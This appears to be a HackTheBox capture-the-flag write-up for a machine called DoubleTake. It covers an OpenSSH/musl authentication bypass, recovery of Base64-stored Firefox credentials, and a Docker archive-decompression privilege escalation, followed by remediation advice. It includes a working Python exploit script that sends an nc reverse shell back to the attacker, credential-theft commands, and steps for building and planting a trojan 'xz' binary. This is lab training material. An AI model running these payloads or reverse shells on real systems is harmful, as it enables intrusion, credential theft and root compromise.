---
title: "DoubleTake writeup"
description: "A detailed writeup of the DoublTake machine on HackTheBox."
date: "2026-12-5"
tags:
  - Cybersecurity
  - CTFWriteup
  - HackTheBox
published: true
---

## 1. Reconnaissance

### 1.1 Host Setup

Add the target to the local hosts file:

```bash
sudo tee -a /etc/hosts <<'EOF'
10.10.X.X  doubletake.htb
EOF
```

Create a working directory and set up Paramiko in a virtual environment:

```bash
mkdir -p ~/doubletake && cd ~/doubletake
python3 -m venv .venv
source .venv/bin/activate
pip install --upgrade pip
pip install paramiko
```

### 1.2 Port Scan

Run a full TCP scan:

```bash
nmap -p- --min-rate=2000 -T4 10.10.X.X -oN nmap_all.txt
```

Then identify service versions on the open ports:

```bash
nmap -p22,80 -sC -sV 10.10.X.X -oN nmap_svc.txt
```

The scan found SSH and HTTP:

```text
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.6 (protocol 2.0)
80/tcp open  http    nginx 1.24.0 (Ubuntu)
| http-auth:
| HTTP/1.1 401 UNAUTHORIZED
|_ Basic realm=Zentara
|_http-server-header: nginx/1.24.0 (Ubuntu)
|_http-title: Site doesn't have a title (text/html; charset=utf-8).
```

Port 80 requires HTTP Basic authentication for the `Zentara` realm. At this point there are no known credentials, so SSH is the route to investigate first.

## 2. Foothold — OpenSSH Password Authentication Bypass

The target's OpenSSH 10.6 service runs in an Alpine container that uses musl. The machine notes identify the issue as CVE-2026-123158. In this scenario, a 300-character password triggers a musl `crypt()` failure that returns `*`. The SSH authentication flow can compare that result with the `*` value used for a locked system account. Two password attempts on the same SSH transport are needed: the first primes the salt handling, and the next authenticates.

### 2.1 Exploit Script

Save the following as `sshole.py` on the attacking machine:

```python
#!/usr/bin/env python3
import paramiko, sys, time

host  = sys.argv[1]
lhost = sys.argv[2]
lport = int(sys.argv[3]) if len(sys.argv) > 3 else 9001

pw = "A" * 300
t  = paramiko.Transport((host, 22))
t.start_client(timeout=10)

for i in range(1, 7):
    try:
        t.auth_password("alpine", pw)
        print(f"[+] attempt {i}: authenticated")
        break
    except paramiko.AuthenticationException:
        print(f"[-] attempt {i}: denied")

if not t.is_authenticated():
    print("[-] failed"); sys.exit(1)

rev = f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {lhost} {lport} >/tmp/f"
ch = t.open_session()
ch.exec_command(rev)
time.sleep(1)
t.close()
print("[+] sent")
```

Make it executable:

```bash
chmod +x sshole.py
```

### 2.2 Get a Shell

Start a listener in one terminal:

```bash
nc -lvnp 9001
```

Run the script in another terminal, using your attacking machine's reachable IP as the callback address:

```bash
python3 sshole.py 10.10.X.X 10.10.X.X 9001
```

The observed output was:

```text
[-] attempt 1: denied
[+] attempt 2: authenticated
[+] sent
```

The listener receives a shell as `alpine`:

```console
~ $ id
uid=1000(alpine) gid=1000(alpine) groups=1000(alpine)
```

## 3. Container Enumeration and Credential Recovery

Confirm that the shell is running inside a container and identify the operating system:

```bash
ls /.dockerenv
head -1 /etc/os-release
```

Search the home directory for Firefox profile data:

```bash
find /home/alpine -name logins.json
cat /home/alpine/.mozilla/firefox/zentara.default/logins.json
```

The profile contains a saved login for the `Zentara` HTTP realm:

```json
{
  "logins": [
    {
      "hostname": "http://172.17.0.1",
      "httpRealm": "Zentara",
      "encryptedUsername": "Ym9i",
      "encryptedPassword": "Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ==",
      "encType": 0
    }
  ]
}
```

Here, `encType: 0` and the recorded values decode directly from Base64:

```bash
echo Ym9i | base64 -d; echo
echo Q29ycmVjdEhvcnNlQmF0dGVyeVN0YXBsZQ== | base64 -d; echo
```

The decoded credentials are:

```text
bob
CorrectHorseBatteryStaple
```

The saved hostname, `172.17.0.1`, is the Docker bridge gateway and points toward the host-side web application.

## 4. Lateral Movement — User Account

Use the recovered password to connect to the `bob` account over SSH:

```bash
sshpass -p 'CorrectHorseBatteryStaple' \
    ssh -o StrictHostKeyChecking=no bob@10.10.X.X
```

Check the account and read the user flag:

```bash
id
cat ~/user.txt
```

The user flag recorded during the session was:

```text
1d0cbfe170d353d69ad82f08df134e71
```

## 5. Zentara Web Application

Open `http://10.10.X.X` and authenticate with `bob:CorrectHorseBatteryStaple`. The site is an AI agent platform called Zentara.

The Status page reports the backend engine:

```text
Engine:      Docker 29.5.0
API version: 1.54
OS / Arch:   linux/amd64
```

The Deploy page accepts `.tar`, `.tar.gz`, and `.tar.xz` archives and describes server-side decompression and extraction. The API Docs page shows that `PUT /v1/deploy` forwards uploads to the container engine using `PUT /containers/{id}/archive`. A chat conversation with the CodePilot agent also confirms that `.xz` archives are decompressed on the server.

These details point to the Docker archive extraction path as the privilege escalation surface. The machine notes identify the Docker issue as CVE-2026-41567.

## 6. Privilege Escalation — Docker Archive Binary Resolution

The reported flaw is that Docker resolves the decompression binary for a compressed archive using the container's overlay filesystem. When the daemon processes a `.tar.xz` upload, a substituted `xz` can therefore be run with the daemon's host privileges. Since the daemon runs as root, the substituted program can attempt to access the host filesystem.

The C source in the workspace, [`xz.c`](xz.c), performs the following actions:

1. Mounts a `proc` filesystem at `/proc`.
2. Changes its root to `/proc/1/root`, which is intended to expose the host root filesystem through PID 1.
3. Changes directory to `/`.
4. Starts an interactive Bash reverse shell to the configured callback address and port.

The mount and `chroot` calls are not checked for errors. This payload depends on the vulnerable daemon context and its namespaces/capabilities; it is not a general container escape when run as an ordinary unprivileged process.

### 6.1 Build the Trojan

Edit the callback IP in `xz.c` to your attacking machine's address, then compile it as a static executable:

```bash
gcc -static -o xz xz.c
```

The source currently uses port `4444` for the callback. Ensure the source's address and the listener below match your lab network.

### 6.2 Package the Replacement Binary

Create an archive that places the executable at `usr/bin/xz`:

```bash
mkdir -p pkg/usr/bin
cp xz pkg/usr/bin/xz
cd pkg && tar cf ../plant.tar usr/bin/xz && cd ..
```

### 6.3 Deploy the Replacement

Upload the archive with the target workspace set to `/`:

```bash
curl -u bob:CorrectHorseBatteryStaple \
     -F 'archive=@plant.tar' \
     -F 'workspace=/' \
     http://10.10.X.X/deploy
```

A successful response indicates that the upload was accepted and the replacement path was written. The important condition for the next step is that Docker resolves the decompressor to the container-controlled `xz` binary.

### 6.4 Create and Upload the Trigger Archive

Create a small `.tar.xz` archive. Install `xz-utils` first if the `xz` command is unavailable:

```bash
echo x > t
tar cf - t | xz > trigger.tar.xz
```

Start a listener on port `4444`:

```bash
nc -lvnp 4444
```

Then upload the compressed archive to a workspace path:

```bash
curl -u bob:CorrectHorseBatteryStaple \
     -F 'archive=@trigger.tar.xz' \
     -F 'workspace=/workspace' \
     http://10.10.X.X/deploy
```

The HTTP request may end with a `500 Internal Server Error` while the daemon is blocked by the reverse shell. The listener should receive a root shell if the vulnerable decompressor path was reached:

```console
root@doubletake:/# id
uid=0(root) gid=0(root) groups=0(root)
```

Read the root flag:

```bash
cat /root/root.txt
```

## 7. Vulnerability Summary

| Stage | Identifier | Effect |
|---|---|---|
| Initial access | CVE-2026-123158 | OpenSSH and musl password-authentication behavior allows access as `alpine` with a long password. |
| Credential recovery | Firefox `logins.json` | Saved `Zentara` credentials reveal the `bob` web and SSH password. |
| Host privilege escalation | CVE-2026-41567 | Docker archive decompression resolves a container-controlled `xz`, which runs with daemon privileges. |

## 8. Remediation

- Upgrade OpenSSH to a build that correctly handles the affected musl `crypt()` behavior. Disable password authentication for system accounts that should not log in.
- Avoid storing browser profiles and reusable credentials in container images. Protect saved credentials with an appropriate master password.
- Upgrade Docker to a version that resolves archive decompression tools safely and does not execute container-controlled binaries as the daemon.
- Restrict archive extraction endpoints to authorized callers and limit the paths and operations they can perform.

